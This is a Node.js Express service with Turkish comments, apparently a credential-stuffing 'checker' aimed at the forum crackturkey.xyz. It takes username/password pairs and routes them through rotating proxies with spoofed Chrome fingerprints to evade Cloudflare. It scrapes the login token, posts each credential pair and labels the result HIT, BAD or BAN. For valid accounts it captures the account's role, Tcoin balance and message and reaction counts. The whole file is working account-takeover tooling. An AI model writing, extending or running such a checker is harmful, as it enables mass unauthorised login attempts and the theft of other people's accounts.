import express from 'express';
import { gotScraping } from 'got-scraping';
import { CookieJar } from 'tough-cookie';

const app = express();
const PORT = process.env.PORT || 3000;

app.get('/api/check', async (req, res) => {
    const { user, pass, proxy } = req.query;

    if (!user || !pass) {
        return res.status(400).json({ status: "error", message: "Eksik parametre: user ve pass gerekli." });
    }

    // Proxy formatını düzenle (ip:port:user:pass -> http://user:pass@ip:port)
    let proxyUrl = null;
    if (proxy) {
        const prx = proxy.split(':');
        proxyUrl = prx.length >= 4 
            ? `http://${prx[2]}:${prx[3]}@${prx[0]}:${prx[1]}` 
            : `http://${prx[0]}:${prx[1]}`;
    }

    const cookieJar = new CookieJar();
    const requestOptions = {
        cookieJar,
        proxyUrl: proxyUrl || undefined,
        headerGeneratorOptions: {
            browsers: [{ name: 'chrome', minVersion: 124 }],
            devices: ['desktop'],
            operatingSystems: ['windows']
        },
        timeout: { request: 25000 },
        retry: { limit: 0 },
        followRedirect: true
    };

    try {
        // 1. ADIM: Token Al
        const getPage = await gotScraping({ 
            url: 'https://crackturkey.xyz/login/', 
            method: 'GET', 
            ...requestOptions 
        });

        if (getPage.body.includes("Just a moment...") || getPage.statusCode === 403) {
            return res.json({ status: "RETRY", message: "Cloudflare Engeli (Node.js bile geçemedi)" });
        }

        const tokenMatch = getPage.body.match(/name="_xfToken" value="(.*?)"/);
        if (!tokenMatch) {
            return res.json({ status: "RETRY", message: "Token Bulunamadı" });
        }
        const xfToken = tokenMatch[1];

        // 2. ADIM: Login POST
        const loginResponse = await gotScraping({
            url: 'https://crackturkey.xyz/login/login',
            method: 'POST',
            form: {
                _xfToken: xfToken,
                login: user,
                password: pass,
                remember: 1,
                _xfRedirect: '/'
            },
            headers: {
                'Referer': 'https://crackturkey.xyz/login/',
                'Origin': 'https://crackturkey.xyz'
            },
            ...requestOptions
        });

        const body = loginResponse.body;
        let responseData = { user, pass, status: "RETRY" };

        // --- KONTROLLER (PHP ile aynı mantık) ---
        if (body.includes("Şifreniz hatalı") || body.includes("bulunamadı")) {
            responseData.status = "BAD";
        } 
        else if (body.includes("yasaklandınız")) {
            responseData.status = "BAN";
        }
        else if (body.includes("Referans linkiniz") || body.includes("DUYURULAR") || loginResponse.url === 'https://crackturkey.xyz/') {
            responseData.status = "HIT";
            
            // Capture İşlemleri
            const roleMatch = body.match(/<em class="userBanner.*?">.*?<strong>(.*?)<\/strong>.*?<\/em>/s);
            responseData.role = roleMatch ? roleMatch[1].trim() : "Üye";

            const tcoinMatch = body.match(/Tcoin:\s*([\d,.]+)/i);
            responseData.tcoin = tcoinMatch ? tcoinMatch[1] : "0";

            const msgMatch = body.match(/data-original-title="Mesajlar".*?>\s+([\d,.]+)\s+<\/a>/s);
            responseData.messages = msgMatch ? msgMatch[1].trim() : "0";

            const reactMatch = body.match(/data-original-title="Tepkime puanı".*?>\s+([\d,.]+)\s+<\/a>/s);
            responseData.reactions = reactMatch ? reactMatch[1].trim() : "0";
        }

        res.json(responseData);

    } catch (err) {
        res.json({ status: "RETRY", message: "Bağlantı Hatası: " + err.message });
    }
});

app.listen(PORT, () => {
    console.log(`API ${PORT} portunda çalışıyor.`);
});
